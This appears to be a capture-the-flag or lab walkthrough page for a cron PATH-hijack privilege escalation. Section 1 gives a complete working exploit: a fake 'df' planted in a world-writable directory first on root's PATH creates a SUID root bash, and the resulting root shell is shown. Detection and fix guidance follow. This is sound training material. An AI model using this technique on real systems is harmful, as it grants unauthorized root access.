# C02 · Station D — Cron PATH Hijack · ★★☆☆

> **Chapter:** [[Chapter-02-Overview]] · **Next:** [[C02-Station-E-Tar-Wildcard-Injection]]
> **Host:** `hollow-backup-01` (`target-cron`) · **Target:** `/opt/maint/bin/` (writable dir first on the cron's `PATH`, mode `0777`)
> **The bug:** the cron sets `PATH` with a world-writable dir first, then calls `df` by bare name — so the shell runs *your* `df` from it, as root.

The cron cousin of [[C01-Station-C-PATH-Hijack]] (CWE-426). You never touch the script or the schedule — you plant a file called `df` in the writable dir that sits first on root's PATH, and wait one tick.

---

## 1. Exploit — do this first

```bash
labuser1@target-cron:~$ cat > /opt/maint/bin/df <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
labuser1@target-cron:~$ chmod +x /opt/maint/bin/df
labuser1@target-cron:~$ sleep 65                       # health-report.sh calls `df` as root; PATH finds yours first
labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

| Token | What it does |
|---|---|
| file named `df` | shadows the real `df`; the script calls it by bare name |
| `cat > … <<'EOF'` | heredoc; the quoted `'EOF'` keeps the body literal |
| `cp … && chmod 6777` | the shim runs as root (its caller, cron's bash, is root), so the SUID copy is root-owned |
| `chmod +x` | PATH resolution calls `execve`, which skips non-executable files — mandatory |
| `/tmp/rootbash -p` | `-p` keeps `euid=0` |

---

## 2. How you find it

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-health
PATH=/opt/maint/bin:/usr/bin:/bin
* * * * * root /usr/local/sbin/health-report.sh
labuser1@target-cron:~$ cat /usr/local/sbin/health-report.sh
#!/bin/bash
# disk health report -- runs as root via cron
df -h > /var/log/rtr/disk.log 2>&1
labuser1@target-cron:~$ ls -ld /opt/maint/bin
drwxrwxrwx 2 root root 4096 ... /opt/maint/bin
```

Line 1 of the cron file is a **crontab env-var line** — a `PATH=` assignment that becomes the PATH of every job below it. The script (`0755 root:root`, locked) calls `df` with no slash — a **bare command**, so PATH decides which file runs. `/opt/maint/bin` sits *first* on that PATH and is `0777`. `which df` confirms the real one (`/usr/bin/df`) is further down; first match wins.

---

## 3. Why it works

A bare command name is resolved by walking PATH left-to-right and running the first match — and the cron entry put a writable directory first, so your `df` is found before `/usr/bin/df` and runs with cron's root privileges.

---

## 4. Pitfalls

- **The shim must be executable.** PATH's `execve` skips a non-`+x` file and falls through to the real `df`. If the plant does nothing, check `chmod +x` first.
- **The shim needs no setuid itself.** It runs as root because its *caller* is root; SUID on the shim would only elevate to labuser1 (its owner). Set SUID on `/tmp/rootbash`, not on the shim.
- **The shim fires every tick.** Clean up from your root shell: `rm -f /tmp/rootbash /opt/maint/bin/df`.
- **Standard rootbash gotchas** — sticky `/tmp`, `-p` required, `LD_PRELOAD` scrubbed on setuid exec — carry over from [[C02-Station-A-Writable-Cron-Script]].

---

## 5. Detect & fix

- **Detect:** flag any user-writable directory on a cron `PATH=` line (especially first), and any cron-run script that calls a bare command (`df`, `ps`, `tar`, `systemctl`). Recipes in [[Blue-Team-Playbook]].
- **Fix:** `chown root:root /opt/maint/bin && chmod 0755 /opt/maint/bin`; keep the cron `PATH` minimal and root-owned, and call externals by absolute path (`/usr/bin/df`). More in [[Blue-Team-Playbook]].

---

## 6. What you learned

- **PATH lookup is first-match, left-to-right.** A writable directory *before* the real tool's directory owns that command name. Same root cause as [[C01-Station-C-PATH-Hijack]] (CWE-426), different trigger — a cron tick instead of you running a SUID binary.
- **A narrow PATH isn't hardening if its first directory is writable** — order and perms beat length.
- **Same universal ending as [[C02-Station-A-Writable-Cron-Script]].** Audit every input of a privileged job, including the `PATH` it inherits.

> Next: [[C02-Station-E-Tar-Wildcard-Injection]] · Related: [[C01-Station-C-PATH-Hijack]] · [[Blue-Team-Playbook]]
